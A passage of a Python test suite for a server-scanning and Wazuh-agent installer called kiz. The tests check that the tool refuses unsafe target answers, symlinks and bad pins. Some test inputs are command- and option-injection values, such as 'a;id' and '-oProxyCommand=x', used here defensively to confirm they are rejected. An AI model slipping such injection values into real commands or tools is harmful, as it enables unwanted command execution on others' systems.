                r = ScanHostSaysWhatItCannotCheckTest.scan(self, TARGET_ETC=str(etc), TARGET_VAR_LIB=str(var_lib))
                self.assertNotEqual(r.returncode, 0)
                self.assertIn(f"could not read the package database of batch01 (/var/lib/{db.split('/')[0]})", r.stderr)
                self.assertIn("earlier results are kept", r.stderr)
                self.assertFalse((self.root / "bundle.tar").exists(), "nothing goes to kiz server")

    def test_a_package_database_folder_it_cannot_enter_or_a_dropped_connection_stops_the_scan(self):
        # neither tells "no database": the scan would replace the server's OS vulnerability cards with none
        etc = Path(self.tmp.name) / "etc-probe"
        etc.mkdir()
        (etc / "os-release").write_text(TARGET_ETCS["debian"]["os-release"])
        var_lib = Path(self.tmp.name) / "var-lib-closed"
        (var_lib / "dpkg").mkdir(parents=True)
        (var_lib / "dpkg" / "status").write_text("x")
        (var_lib / "dpkg").chmod(0o600)
        self.addCleanup((var_lib / "dpkg").chmod, 0o755)
        if os.access(var_lib / "dpkg" / "status", os.R_OK):
            self.skipTest("root enters any folder")
        for case, env, said in (
                ("closed folder", {"TARGET_VAR_LIB": str(var_lib)}, "could not read the package database of batch01 (/var/lib/dpkg)"),
                ("dropped connection", {"SSH_DROP_ON": "test -r /var/lib/dpkg/status"},
                 "could not ask batch01 whether it has a dpkg database")):
            with self.subTest(case):
                (self.root / "bundle.tar").unlink(missing_ok=True)
                r = ScanHostSaysWhatItCannotCheckTest.scan(self, TARGET_ETC=str(etc), **env)
                self.assertNotEqual(r.returncode, 0)
                self.assertIn(said, r.stderr)
                self.assertIn("earlier results are kept", r.stderr)
                self.assertFalse((self.root / "bundle.tar").exists(), "nothing goes to kiz server")

    def test_os_release_too_is_read_only_as_a_release_file(self):
        # the one file every scan sends: a link to another file would send all of that file
        secret = Path(self.tmp.name) / "app.conf"
        secret.write_text("password=hunter2\n")
        etc = Path(self.tmp.name) / "etc-os-link"
        etc.mkdir()
        (etc / "os-release").symlink_to(secret)
        r = ScanHostSaysWhatItCannotCheckTest.scan(self, TARGET_ETC=str(etc))
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("could not read /etc/os-release of batch01 as a release file", r.stderr)
        self.assertFalse((self.root / "bundle.tar").exists(), "nothing goes to kiz server")
        # the usual link, to /usr/lib/os-release, is read, and a huge one is cut
        usr_lib = Path(self.tmp.name) / "usr-lib-os"
        usr_lib.mkdir()
        (usr_lib / "os-release").write_text(TARGET_ETCS["debian"]["os-release"] + "#" * (1 << 20))
        (etc / "os-release").unlink()
        (etc / "os-release").symlink_to(usr_lib / "os-release")
        (etc / "debian_version").write_text("12.8\n")
        r = ScanHostSaysWhatItCannotCheckTest.scan(self, TARGET_ETC=str(etc))
        self.assertEqual(r.returncode, 0, r.stderr)
        sent = (self.bundle() / "rootfs" / "etc" / "os-release").read_text()
        self.assertEqual(sent, (TARGET_ETCS["debian"]["os-release"] + "#" * (1 << 20))[:65536])

    def test_a_server_with_os_release_in_usr_lib_only_has_its_os_named_in_the_ledger_too(self):
        # read for Trivy from /usr/lib, it is the ledger's OS name too, and the scan goes on to the host's facts
        etc = Path(self.tmp.name) / "etc-no-os-release"
        etc.mkdir()
        (etc / "debian_version").write_text("12.8\n")
        usr_lib = Path(self.tmp.name) / "usr-lib-only"
        usr_lib.mkdir()
        (usr_lib / "os-release").write_text('PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"\nID=debian\nVERSION_ID="12"\n')
        r = ScanHostSaysWhatItCannotCheckTest.scan(self, TARGET_ETC=str(etc), TARGET_USR_LIB=str(usr_lib))
        self.assertEqual(r.returncode, 0, r.stderr)
        meta = json.loads((self.bundle() / "meta.json").read_text())
        self.assertIn("Debian GNU/Linux 12 (bookworm)", json.dumps(meta, ensure_ascii=False))
        self.assertIn("batch01.example", json.dumps(meta))

    def test_a_link_to_nothing_or_a_fifo_in_place_of_the_file_stops_the_scan(self):
        # a broken-into target: no "none there" (no OS told), and no head left waiting on a FIFO
        for case in ("dangling link", "fifo"):
            with self.subTest(case):
                etc = Path(self.tmp.name) / f"etc-{case.replace(' ', '-')}"
                etc.mkdir()
                (etc / "os-release").write_text(TARGET_ETCS["debian"]["os-release"])
                if case == "fifo":
                    os.mkfifo(etc / "debian_version")
                else:
                    (etc / "debian_version").symlink_to(etc / "gone")
                (self.root / "bundle.tar").unlink(missing_ok=True)
                r = ScanHostSaysWhatItCannotCheckTest.scan(self, TARGET_ETC=str(etc))
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("could not read /etc/debian_version of batch01 as a release file", r.stderr)
                self.assertFalse((self.root / "bundle.tar").exists(), "nothing goes to kiz server")


class ScanInstallSendsTest(unittest.TestCase):
    """scripts/scan-install.sh with stand-ins for ssh and kiz server: what it sends to run as root on the target, and
    what stops it before the target's sudo runs anything (run for real in tests/test_scan_install.py)."""

    KEY = "007 batch01 any " + "0123456789abcdef" * 4

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name) / "kiz"
        (self.root / "scripts").mkdir(parents=True)
        for name in ("scan-install.sh", "wazuh-agent-setup.sh", "kiz-agent"):
            shutil.copy(REPO / "scripts" / name, self.root / "scripts" / name)
        copy_ui_lib(self.root)
        (self.root / "config").mkdir()
        shutil.copy(REPO / "config" / "betterleaks.toml", self.root / "config" / "betterleaks.toml")
        (self.root / "versions.env").write_text("WAZUH_VERSION=4.14.9\n" + ScanHostSaysWhatItCannotCheckTest.BETTERLEAKS)
        (self.root / ".kiz-server").write_text("kizsrv\n")
        import base64
        key = base64.b64encode(self.KEY.encode()).decode()
        # kiz server: its Wazuh's version ($MGR), the files to skip ($SKIP; SKIP_FAIL), whose registration ($KEYED),
        # the key ($KEY_SAID, else this test's)
        (self.root / "scripts" / "on-server.sh").write_text(
            '#!/usr/bin/env bash\nprintf "%s\\n" "$*" >> "$(dirname "$0")/../server.log"\n'
            'printf "%s\\n" "${KIZ_SERVER:-}" >> "$(dirname "$0")/../server.names"\n'
            'case "$*" in\n'
            '  *wazuh-control*) echo "${MGR:-v4.14.9}" ;;\n'
            '  *secrets-skip*) [[ -n "${SKIP_FAIL:-}" ]] && exit 1; printf "%b" "${SKIP:-}"; echo "secrets-skip: complete" ;;\n'
            '  *"agent-key keyed"*) echo "${KEYED-kiz}" ;;\n'
            f'  *"agent-key --print"*) [[ -n "${{KEY_FOREIGN:-}}" ]] && {{ echo "kiz server\'s Wazuh has a registration of batch01 whose key kiz did not make" >&2; exit 3; }}; echo "${{KEY_SAID-{key}}}" ;;\n'
            'esac\n')
        (self.root / "scripts" / "on-server.sh").chmod(0o755)
        (self.root / "bin").mkdir()
        # ssh: -G names kiz server 10.0.0.5 and the target's user admin; the checks answer $FACTS; the setup's program
        # is kept (wrapper.sh) and sudo there says nothing and ends (as when it refuses)
        (self.root / "bin" / "ssh").write_text(
            '#!/usr/bin/env bash\nd="$(dirname "$0")/.."\n'
            '[[ "$1" == -G ]] && { printf "hostname %s\\nuser admin\\n" "${SSH_G_HOST:-10.0.0.5}"; exit 0; }\n'
            'printf "%s\\n" "$*" >> "$d/ssh.log"\nenv >> "$d/ssh.env"\n'
            'c="${*: -1}"\n'
            'b64="${c#*echo }"; b64="${b64%% *}"; prog="$(printf "%s" "$b64" | base64 -d | gunzip)"\n'
            'if [[ "$prog" == *"sudo -k -n -- /usr/bin/env true"* ]]; then printf "%s" "$prog" > "$d/facts.sh"; '
            'printf "%b" "${FACTS:-sudo=free\\npm=apt\\ninstalled=\\n'
            'reach=ok\\nfree=/var 9999999\\nfree=/opt 9999999\\n}"; exit 0; fi\n'
            'printf "%b" "${SETUP_SAYS:-}"; printf "%s" "$prog" > "$d/wrapper.sh"; exit 1\n')   # root_says and others replace this end
        (self.root / "bin" / "ssh").chmod(0o755)

    def test_what_the_target_answers_never_acts_on_this_terminal(self):
        # ESC [2K, a lone \r, C1 as UTF-8 writes it, and one that joins only once the byte inside it is gone
        odd = r"no\r\033[2K\0302\0233J\0302\001\0233J 共有"
        ok = r"pm=apt\ninstalled=\nreach=ok\nfree=/var 9999999\nfree=/opt 9999999\n"
        for env in ({"FACTS": rf"sudo=no {odd}\n{ok}"}, {"SETUP_SAYS": odd + r"\n"}):
            with self.subTest(env=env):
                r = self.run_it(**env)
                self.assertEqual(r.returncode, 1)
                self.assertIn("共有", r.stderr)
                self.assertEqual([c for c in r.stderr if c != "\n" and unicodedata.category(c)[0] == "C"], [])

    def run_it(self, **env):
        e = {k: v for k, v in os.environ.items() if k != "KIZ_SERVER"}
        e = {**e, "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}", **env}
        return subprocess.run([str(self.root / "scripts" / "scan-install.sh"), "batch01", "batch01.example", "/x/c"],
                              capture_output=True, text=True, env=e, stdin=subprocess.DEVNULL, timeout=60,
                              start_new_session=True)

    def sent(self):
        """The program the setup's session runs as the ssh user, and the values it gives the root process."""
        text = (self.root / "wrapper.sh").read_text()
        envs = shlex.split(re.search(r"^envs=\((.*)\)$", text, re.M)[1])
        return text, dict(e.split("=", 1) for e in envs)

    def test_the_root_process_gets_this_folder_s_setup_kiz_agent_settings_and_pins(self):
        import base64, gzip
        r = self.run_it(SKIP=".env.prd\\nmaster.key\\n")
        self.assertEqual(r.returncode, 1, r.stderr)       # sudo there said nothing (the stand-in)
        self.assertIn("sudo on batch01 did not run the setup without a password", r.stderr)
        text, env = self.sent()
        self.assertEqual({k: env[k] for k in ("WAZUH_VERSION", "WAZUH_MANAGER", "WAZUH_AGENT_NAME", "KIZ_TARGET_HOSTNAME",
                                              "WAZUH_REPO_KEY_FPR", "BETTERLEAKS_VERSION", "BETTERLEAKS_SHA256_LINUX_X64",
                                              "BETTERLEAKS_SHA256_LINUX_ARM64", "KIZ_SECRETS_SKIP")},
                         {"WAZUH_VERSION": "4.14.9", "WAZUH_MANAGER": "10.0.0.5", "WAZUH_AGENT_NAME": "batch01",
                          "KIZ_TARGET_HOSTNAME": "batch01.example",
                          "WAZUH_REPO_KEY_FPR": "0DCFCA5547B19D2A6099506096B3EE5F29111145", "BETTERLEAKS_VERSION": "1.9.0",
                          "BETTERLEAKS_SHA256_LINUX_X64": "a" * 64, "BETTERLEAKS_SHA256_LINUX_ARM64": "b" * 64,
                          "KIZ_SECRETS_SKIP": ".env.prd,master.key"})
        agent = gzip.decompress(base64.b64decode(env["KIZ_AGENT_GZ"])).decode()
        self.assertEqual(bash_program(agent), bash_program((REPO / "scripts" / "kiz-agent").read_text()))
        self.assertEqual(gzip.decompress(base64.b64decode(env["KIZ_BL_CONFIG_GZ"])),
                         (REPO / "config" / "betterleaks.toml").read_bytes())
        setup = gzip.decompress(base64.b64decode(re.search(r'setup="\$\(printf "%s" ([A-Za-z0-9+/=]+) \|', text)[1])).decode()
        self.assertEqual(bash_program(setup), bash_program((REPO / "scripts" / "wazuh-agent-setup.sh").read_text()))
        # no key, no password in it: they come on the connection, after sudo let the setup run
        self.assertNotIn("0123456789abcdef", text)
        self.assertIn('exec env LC_ALL=C sudo -k -n -- "${run[@]}"', text)
        # a program well under what one argument may hold on Linux (128 KiB)
        self.assertLess(len(self.ssh_log().splitlines()[-1]), 100_000)
        # the key is not asked for: the root process never said it was ready
        self.assertNotIn("agent-key --print", (self.root / "server.log").read_text())

    def ssh_log(self):
        return (self.root / "ssh.log").read_text()

    def test_what_stops_it_before_the_targets_sudo_runs_anything(self):
        free = "sudo=free\\npm=apt\\ninstalled=\\nreach=ok\\nfree=/var 9999999\\nfree=/opt 9999999\\n"
        cases = {
            "skip list": ({"SKIP_FAIL": "1"}, "could not get the files to skip from kiz server"),
            "skip list cut": ({"SKIP": "a;id\\n"}, "could not get the files to skip from kiz server"),
            "kiz server's version": ({"MGR": "v4.14.10"}, "kiz server's Wazuh is 4.14.10, and the kiz on this PC installs 4.14.9"),
            "no answer": ({"MGR": "error"}, "kiz server's Wazuh did not say its version"),
            "registration busy": ({"KEYED": "busy"}, "another ./kiz agent-key or ./kiz update"),
            "registration not kiz's": ({"KEYED": "other"}, "whose key kiz did not make"),
            "kiz server's address": ({"SSH_G_HOST": "-oProxyCommand=x"}, "ssh gives no address for kiz server"),
            "registration unknown": ({"KEYED": ""}, "could not tell whose registration of batch01"),
            "requiretty": ({"FACTS": free.replace("sudo=free", "sudo=tty")}, "needs a terminal (requiretty)"),
            "no sudo": ({"FACTS": free.replace("sudo=free", "sudo=no admin is not in the sudoers file.")},
                        "admin may not run commands as root with sudo on batch01 (sudo said: admin is not in the sudoers file.)"),
            "newer agent": ({"FACTS": free.replace("installed=", "installed=4.14.10-1")},
                            "the Wazuh agent on batch01 is 4.14.10-1, newer than 4.14.9-1"),
            "newer release": ({"FACTS": free.replace("installed=", "installed=4.14.9-2")},
                              "the Wazuh agent on batch01 is 4.14.9-2, newer than 4.14.9-1"),
            "an epoch": ({"FACTS": free.replace("installed=", "installed=1:4.14.8-1")}, "newer than 4.14.9-1"),
            "no package manager": ({"FACTS": free.replace("pm=apt", "pm=none")}, "neither apt nor dnf or yum"),
            "no free space read": ({"FACTS": free.replace("free=/opt 9999999\\n", "")}, "could not read the free space on /opt"),
            "half installed": ({"FACTS": free.replace("installed=", "installed=broken")}, "half installed or half removed"),
            "unreadable version": ({"FACTS": free.replace("installed=", "installed=x.y")}, "could not read the version"),
            "1514": ({"FACTS": free.replace("reach=ok", "reach=no")}, "batch01 cannot reach kiz server (10.0.0.5) on 1514"),
            "disk": ({"FACTS": free.replace("/opt 9999999", "/opt 1024")}, "batch01 has 1 MB free on /opt"),
        }
        for case, (env, said) in cases.items():
            with self.subTest(case):
                for f in ("wrapper.sh", "ssh.log", "server.log"):
                    (self.root / f).unlink(missing_ok=True)
                r = self.run_it(**env)
                self.assertEqual(r.returncode, 1, r.stderr)
                self.assertIn(said, r.stderr)
                self.assertIn("./kiz scan batch01", r.stderr)
                self.assertFalse((self.root / "wrapper.sh").exists())          # nothing ran with sudo
                asked = self.root / "server.log"
                self.assertNotIn("agent-key --print", asked.read_text() if asked.exists() else "")   # no key made

    def test_an_older_or_the_same_agent_goes_on_to_the_setup(self):
        for have in ("4.14.8-1", "4.14.9-1", "4.13.99-3", "4.14.9"):
            with self.subTest(have=have):
                (self.root / "wrapper.sh").unlink(missing_ok=True)
                self.run_it(FACTS=f"sudo=free\\npm=apt\\ninstalled={have}\\nreach=ok\\nfree=/var 9999999\\nfree=/opt 9999999\\n")
                self.assertTrue((self.root / "wrapper.sh").exists())

    def test_a_pin_missing_or_not_what_the_target_takes_stops_before_any_ssh(self):
        good = {"BETTERLEAKS_VERSION": "1.9.0", "BETTERLEAKS_SHA256_LINUX_X64": "a" * 64,
                "BETTERLEAKS_SHA256_LINUX_ARM64": "b" * 64, "WAZUH_REPO_KEY_FPR": "0DCFCA5547B19D2A6099506096B3EE5F29111145"}
        for name, bad in (("BETTERLEAKS_SHA256_LINUX_ARM64", "dead"), ("BETTERLEAKS_VERSION", "1.9"),
                          ("BETTERLEAKS_SHA256_LINUX_X64", "A" * 64), ("WAZUH_REPO_KEY_FPR", "0dcfca5547b19d2a6099506096b3ee5f29111145"),
                          ("WAZUH_REPO_KEY_FPR", "0DCF"), ("BETTERLEAKS_SHA256_LINUX_ARM64", None),
                          # what comes before a value of the right shape would go to the target too
                          ("BETTERLEAKS_SHA256_LINUX_X64", "x;" + "a" * 64), ("BETTERLEAKS_VERSION", "x;1.9.0"),
                          ("WAZUH_REPO_KEY_FPR", "x;0DCFCA5547B19D2A6099506096B3EE5F29111145")):
            with self.subTest(name=name, bad=bad):
                (self.root / "ssh.log").unlink(missing_ok=True)
                (self.root / "versions.env").write_text("WAZUH_VERSION=4.14.9\n" + "".join(
                    f"{k}={bad if k == name else v}\n" for k, v in good.items() if not (k == name and bad is None)))
                r = self.run_it()
                self.assertEqual(r.returncode, 1, r.stderr)
                self.assertIn(f"{name} ", r.stderr)
                self.assertFalse((self.root / "ssh.log").exists())

    def test_kiz_server_is_named_never_guessed(self):
        (self.root / ".kiz-server").unlink()
        r = self.run_it()
        self.assertEqual(r.returncode, 1, r.stderr)
        self.assertIn("ERROR: no kiz server is named on this PC, so kiz cannot get batch01's Wazuh key, and nothing was "
                      "changed on batch01. Name it once, in the kiz folder, then scan again:\n"
                      "      echo <ssh name of kiz server> > .kiz-server\n", r.stderr)
        self.assertIn("<ssh name of kiz server>: the name you use with ssh to log in to kiz server as its admin", r.stderr)
        self.assertTrue(r.stderr.endswith("      ./kiz scan batch01\n"), r.stderr)
        self.assertFalse((self.root / "server.log").exists())
        self.assertFalse((self.root / "ssh.log").exists())
        r = self.run_it(KIZ_SERVER="kizsrv")   # KIZ_SERVER names it too
        self.assertTrue((self.root / "server.log").exists())

    def test_every_question_to_kiz_server_goes_to_the_one_chosen_at_the_start(self):
        # .kiz-server may change while the user types the password: the key comes from the server checked first
        self.root_says()
        self.run_it()
        names = (self.root / "server.names").read_text().splitlines()
        self.assertEqual(set(names), {"kizsrv"})
        self.assertGreaterEqual(len(names), 4)   # version, files to skip, registration, key

    def root_says(self, after_key=""):
        """The session of the setup: the root process says it runs and is ready (with this run's word, from the
        program), keeps what comes on the connection (got), then says <after_key> and ends as $SETUP_RC says."""
        ssh = self.root / "bin" / "ssh"
        ssh.write_text(ssh.read_text().replace(
            '> "$d/wrapper.sh"; exit 1\n',
            '> "$d/wrapper.sh"; n="$(sed -n "s/.*KIZ_NONCE=\\([0-9a-f]\\{32\\}\\).*/\\1/p" "$d/wrapper.sh" | head -n 1)"; '
            f'echo "$n" > "$d/nonce"; echo "kiz-root $n"; echo "kiz-ready $n"; cat > "$d/got"; {after_key} '
            'exit "${SETUP_RC:-0}"\n'))

    def test_a_key_that_is_not_this_servers_is_not_sent(self):
        # the root process said it is ready, and kiz server gave something else
        import base64
        self.root_says()
        for said in ("", "not base64!", base64.b64encode(b"007 batch02 any " + b"0" * 64).decode(),
                     base64.b64encode(b"007 batch01 1.2.3.4 " + b"0" * 64).decode(),
                     base64.b64encode(b"007 batch01 any " + b"0" * 64 + b"\n008 x any " + b"0" * 64).decode(),
                     # bash's $(...) would drop the last newline and a NUL: the key would not be the one kiz server gave
                     base64.b64encode(b"007 batch01 any " + b"0" * 64 + b"\n").decode(),
                     base64.b64encode(b"00\x007 batch01 any " + b"0" * 64).decode()):
            with self.subTest(said=said[:20]):
                (self.root / "got").unlink(missing_ok=True)
                r = self.run_it(KEY_SAID=said)
                self.assertEqual(r.returncode, 1, r.stderr)
                self.assertIn("gave no Wazuh key of batch01 in the form kiz makes", r.stderr)
                self.assertEqual((self.root / "got").read_text(), "")      # the connection got nothing
        (self.root / "got").unlink()
        self.run_it()
        nonce = (self.root / "nonce").read_text().strip()
        self.assertEqual((self.root / "got").read_text(),
                         f"kiz-key {nonce} {base64.b64encode(self.KEY.encode()).decode()}\n")

    def test_a_registration_kiz_did_not_make_that_appears_before_the_key_is_not_replaced(self):
        # kiz server checks the owner again when it gives the key, in the same step (its lock)
        self.root_says()
        r = self.run_it(KEY_FOREIGN="1")
        self.assertEqual(r.returncode, 1, r.stderr)
        self.assertIn("./kiz agent-key --print wazuh batch01 --keep-others", (self.root / "server.log").read_text())
        self.assertIn("      ./kiz agent-key --copy wazuh batch01\n", r.stderr)
        self.assertEqual((self.root / "got").read_text(), "")

    def test_ending_stops_the_ssh_of_the_setup_too(self):
        # Ctrl+C (TERM) while the setup's ssh runs: that ssh, not only the shell that started it, must stop
        ssh = self.root / "bin" / "ssh"
        ssh.write_text(ssh.read_text().replace('> "$d/wrapper.sh"; exit 1\n',
                                               '> "$d/wrapper.sh"; echo $$ > "$d/ssh.pid"; exec sleep 60\n'))
        e = {k: v for k, v in os.environ.items() if k != "KIZ_SERVER"}
        e["PATH"] = f"{self.root / 'bin'}:{os.environ['PATH']}"
        p = subprocess.Popen([str(self.root / "scripts" / "scan-install.sh"), "batch01", "batch01.example", "/x/c"],
                             stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, env=e,
                             start_new_session=True)
        pidf = self.root / "ssh.pid"
        for _ in range(100):
            if pidf.exists() and pidf.read_text().strip():
                break
            time.sleep(0.1)
        ssh_pid = int(pidf.read_text())
        p.terminate()
        p.wait(timeout=20)
        for _ in range(50):
            try:
                os.kill(ssh_pid, 0)
            except ProcessLookupError:
                break
            time.sleep(0.1)
        else:
            os.kill(ssh_pid, signal.SIGKILL)
            self.fail("the setup's ssh still runs after ./kiz scan ended")

    def test_the_target_reads_its_agents_package_with_the_setups_own_function(self):
        # one reading for the PC's check and the root process: dpkg's config-files, rpm's epoch (PR #115's review, M4)
        self.run_it()
        facts = (self.root / "facts.sh").read_text()
        own = subprocess.run(["bash", "-c", 'source "$1" && declare -f kiz_wazuh_installed', "-",
                              str(REPO / "scripts" / "wazuh-agent-setup.sh")], capture_output=True, text=True, check=True)
        self.assertTrue(facts.startswith(own.stdout), facts[:300])
        self.assertIn('echo "installed=$(kiz_wazuh_installed)"', facts)

    def test_a_stage_that_keeps_talking_still_ends_at_its_deadline(self):
        # each line read gave the wait its whole time again: a setup that prints forever was waited for forever
        ssh = self.root / "bin" / "ssh"
        ssh.write_text(ssh.read_text().replace('> "$d/wrapper.sh"; exit 1\n',
                                               '> "$d/wrapper.sh"; while :; do echo working; sleep 0.2; done\n'))
        start = time.time()
        r = self.run_it(KIZ_SUDO_SECONDS="2")
        self.assertLess(time.time() - start, 20)
        self.assertEqual(r.returncode, 1, r.stderr)
        self.assertIn("did not run the setup within 2 s", r.stderr)

    def test_a_setup_whose_ssh_does_not_end_is_stopped_at_its_deadline(self):
        # its output closed (the end of the lines), its ssh still there: waiting for it had no end
        self.root_says('echo "kiz-configured $n"; exec >&- 2>&-; sleep 60;')
        start = time.time()
        r = self.run_it(KIZ_SETUP_SECONDS="3")
        self.assertLess(time.time() - start, 30)
        self.assertEqual(r.returncode, 1, r.stderr)
        self.assertIn("did not end within 3 s", r.stderr)

    def test_an_ssh_that_does_not_stop_when_asked_is_stopped_all_the_same(self):
        # the review's round 1: kill, then a wait with no end, for an ssh that does not end on SIGTERM
        self.root_says('trap "" TERM; echo "kiz-configured $n"; exec >&- 2>&-; while :; do sleep 1; done;')
        ssh = self.root / "bin" / "ssh"
        ssh.write_text(ssh.read_text().replace("#!/usr/bin/env bash\n", "#!/usr/bin/env bash\ntrap '' TERM\n", 1))
        start = time.time()
        r = self.run_it(KIZ_SETUP_SECONDS="3")
        self.assertLess(time.time() - start, 40)
        self.assertEqual(r.returncode, 1, r.stderr)
        self.assertIn("did not end within 3 s", r.stderr)

    def test_configured_is_said_only_when_the_setup_said_it_finished(self):
        for said, rc, want in (("", "0", "the setup on batch01 stopped"), ("", "2", "the setup on batch01 stopped"),
                               ('echo "kiz-configured $n";', "0", "batch01: Wazuh agent: configured, connected"),
                               ('echo "kiz-configured $n";', "2", "batch01: Wazuh agent: configured, waiting for a report"),
                               ('echo "kiz-configured $n";', "1", "the setup on batch01 stopped")):
            with self.subTest(said=said, rc=rc):
                self.setUp()   # a folder of its own: root_says changes the ssh stand-in
                self.root_says(said)
                r = self.run_it(SETUP_RC=rc)
                self.assertIn(want, r.stderr)
                self.assertEqual(r.returncode, 0 if "configured," in want else 1, r.stderr)
                self.assertNotIn("kiz-configured", r.stderr)

    def test_the_password_goes_first_on_the_connection_and_into_no_environment(self):
        # what is typed at kiz's prompt (KIZ_TTY: a file standing for the terminal); p and key exported by the user's
        # shell must not carry it into a program's environment
        import pty
        typed = "pw " + "x" * 8
        master, slave = pty.openpty()
        self.addCleanup(os.close, master)
        self.addCleanup(os.close, slave)
        os.write(master, (typed + "\n").encode())   # typed ahead: it waits in the terminal for the read
        tty = os.ttyname(slave)
        ssh = self.root / "bin" / "ssh"
        ssh.write_text(ssh.read_text().replace('> "$d/wrapper.sh"; exit 1\n',
                                               '> "$d/wrapper.sh"; IFS= read -r l; printf "%s" "$l" > "$d/first"; exit 1\n'))
        free = "sudo=asks\\npm=apt\\ninstalled=\\nreach=ok\\nfree=/var 9999999\\nfree=/opt 9999999\\n"
        r = self.run_it(FACTS=free, KIZ_TTY=tty, p="old", key="old")
        self.assertEqual(r.returncode, 1, r.stderr)
        self.assertEqual((self.root / "first").read_text(), typed)
        self.assertNotIn(typed, (self.root / "ssh.env").read_text())
        self.assertNotIn(typed, r.stdout + r.stderr)
        self.assertIn("sudo -k -S -p", (self.root / "wrapper.sh").read_text())
        shown = b""
        while select.select([master], [], [], 0.2)[0]:
            shown += os.read(master, 4096)
        self.assertRegex(shown, rb"\(asked here on this PC; kiz gives it only to sudo on batch01\): \r?\n")


    # what the weekly mutation found no test for (issue #120): the probe run on the target, each stop's message, the
    # checks of what kiz server and the target say, and the clean-up

    def probe_for_real(self, **tools):
        """The ssh stand-in runs the probe's command itself (what the target's shell runs), with only these programs:
        sudo, timeout and the package tools as <name>=<shell code>, df answering /var 111, /opt 222, / 333."""
        tbin = self.root / "tbin"
        tbin.mkdir(exist_ok=True)
        for name in ("bash", "sh", "base64", "gzip", "gunzip", "head", "tr", "awk", "cat"):
            (tbin / name).unlink(missing_ok=True)
            (tbin / name).symlink_to(shutil.which(name))
        df = 'case "$2" in /var) n=111 ;; /opt) n=222 ;; /) n=333 ;; *) n=0 ;; esac\necho "Filesystem 1024-blocks Used Available"\necho "fs 1 1 $n"\n'
        for name, code in {"df": df, **tools}.items():
            (tbin / name).write_text("#!" + shutil.which("bash") + "\n" + code)
            (tbin / name).chmod(0o755)
        ssh = self.root / "bin" / "ssh"
        ssh.write_text(ssh.read_text().replace(
            'printf "%s" "$prog" > "$d/facts.sh"; ',
            'printf "%s" "$prog" > "$d/facts.sh"; PATH="$d/tbin" bash -c "$c" | tee "$d/facts.out"; exit 0; '))

    def test_the_probe_on_the_target_says_what_its_sudo_tools_and_room_are(self):
        sudo_ok = "exit 0\n"
        cases = {
            "all there": ({"sudo": sudo_ok, "apt-get": "", "timeout": "exit 0\n"},
                          "sudo=free\npm=apt\ninstalled=\nreach=ok\nfree=/var 111\nfree=/opt 222\n"),
            "asks": ({"sudo": 'echo "sudo: a password is required" >&2; exit 1\n', "dnf": "", "timeout": "exit 1\n"},
                     "sudo=asks\npm=dnf\ninstalled=\nreach=no\n"),
            "asks, interactive": ({"sudo": 'echo "sudo: interactive authentication is required" >&2; exit 1\n', "yum": ""},
                                  "sudo=asks\npm=dnf\n"),
            "tty": ({"sudo": 'echo "sudo: sorry, you must have a tty to run sudo" >&2; exit 1\n'}, "sudo=tty\npm=none\n"),
            "refused": ({"sudo": 'printf "admin is not\\033[31m in sudoers\\nsecond line\\n" >&2; exit 1\n'},
                        "sudo=no admin is not[31m in sudoers\npm=none\n"),
            "installed": ({"sudo": sudo_ok, "apt-get": "", "dpkg-query": 'printf "install ok installed 4.14.9-1"\n'},
                          "installed=4.14.9-1\n"),
        }
        for case, (tools, want) in cases.items():
            with self.subTest(case):
                self.setUp()   # a folder of its own: the tools differ
                self.probe_for_real(**tools)
                self.run_it()
                self.assertIn(want, (self.root / "facts.out").read_text())

    def test_each_stop_says_why_and_how_to_try_again(self):
        def check(r, said):
            self.assertEqual(r.returncode, 1, r.stderr)
            self.assertIn(said, r.stderr)
            self.assertIn("    To try batch01 again, on this PC in the kiz folder:\n      ./kiz scan batch01\n", r.stderr)
            self.assertFalse((self.root / "wrapper.sh").exists())   # nothing ran with sudo
        # kiz server's answers in the wrong form
        check(self.run_it(MGR="x4.14.9"), "kiz server's Wazuh did not say its version (it said: x4.14.9)")
        check(self.run_it(SSH_G_HOST="zz.example", MGR="error"), "kiz server's Wazuh did not say its version")
        # what this folder cannot read
        (self.root / "config" / "betterleaks.toml").rename(self.root / "config" / "gone.toml")
        check(self.run_it(), "could not read scripts/kiz-agent, config/betterleaks.toml or scripts/wazuh-agent-setup.sh")
        (self.root / "config" / "gone.toml").rename(self.root / "config" / "betterleaks.toml")
        # kiz server not reached
        on = self.root / "scripts" / "on-server.sh"
        on.write_text(on.read_text().replace("case \"$*\" in\n", "[[ -n \"${DOWN:-}\" ]] && exit 255\ncase \"$*\" in\n"))
        check(self.run_it(DOWN="1"), "could not reach kiz server (kizsrv) over ssh, or its Wazuh did not answer")
        # the target not reached
        ssh = self.root / "bin" / "ssh"
        ssh.write_text(ssh.read_text().replace('if [[ "$prog" == *', '[[ -n "${SSH_DOWN:-}" ]] && exit 255\nif [[ "$prog" == *', 1))
        check(self.run_it(SSH_DOWN="1"), "could not ask batch01 whether it can be set up (ssh failed, above)")
        # the free space in another form, a random value that is not one
        free = "sudo=free\\npm=apt\\ninstalled=\\nreach=ok\\nfree=/var 9999999\\nfree=/opt x9999999\\n"
        check(self.run_it(FACTS=free), "kiz could not read the free space on /opt of batch01 (df -Pk)")
        (self.root / "bin" / "od").write_text("#!/usr/bin/env bash\necho ' zz 01 23 45 67 89 ab cd ef 01 23 45 67 89 ab cd ef 01'\n")
        (self.root / "bin" / "od").chmod(0o755)
        check(self.run_it(), "could not make a random value here (od /dev/urandom).")
        (self.root / "bin" / "od").unlink()
        # sudo asks, and there is no terminal to ask on
        asks = "sudo=asks\\npm=apt\\ninstalled=\\nreach=ok\\nfree=/var 9999999\\nfree=/opt 9999999\\n"
        check(self.run_it(FACTS=asks, KIZ_TTY=str(self.root / "no" / "tty")),
              "sudo on batch01 asks for a password, and this run has no terminal to ask it on (cron, or a pipe)")

    def test_kiz_server_s_version_may_have_more_after_a_space(self):
        self.root_says('echo "kiz-configured $n";')
        r = self.run_it(MGR="v4.14.9 (build 1)")
        self.assertEqual(r.returncode, 0, r.stderr)

    def test_a_key_longer_than_kiz_makes_is_refused_even_in_its_form(self):
        # of the form, and 512 characters of base64 at most: 516 (a 312-character name) is refused
        import base64
        def ok(n):
            name = "a" * n
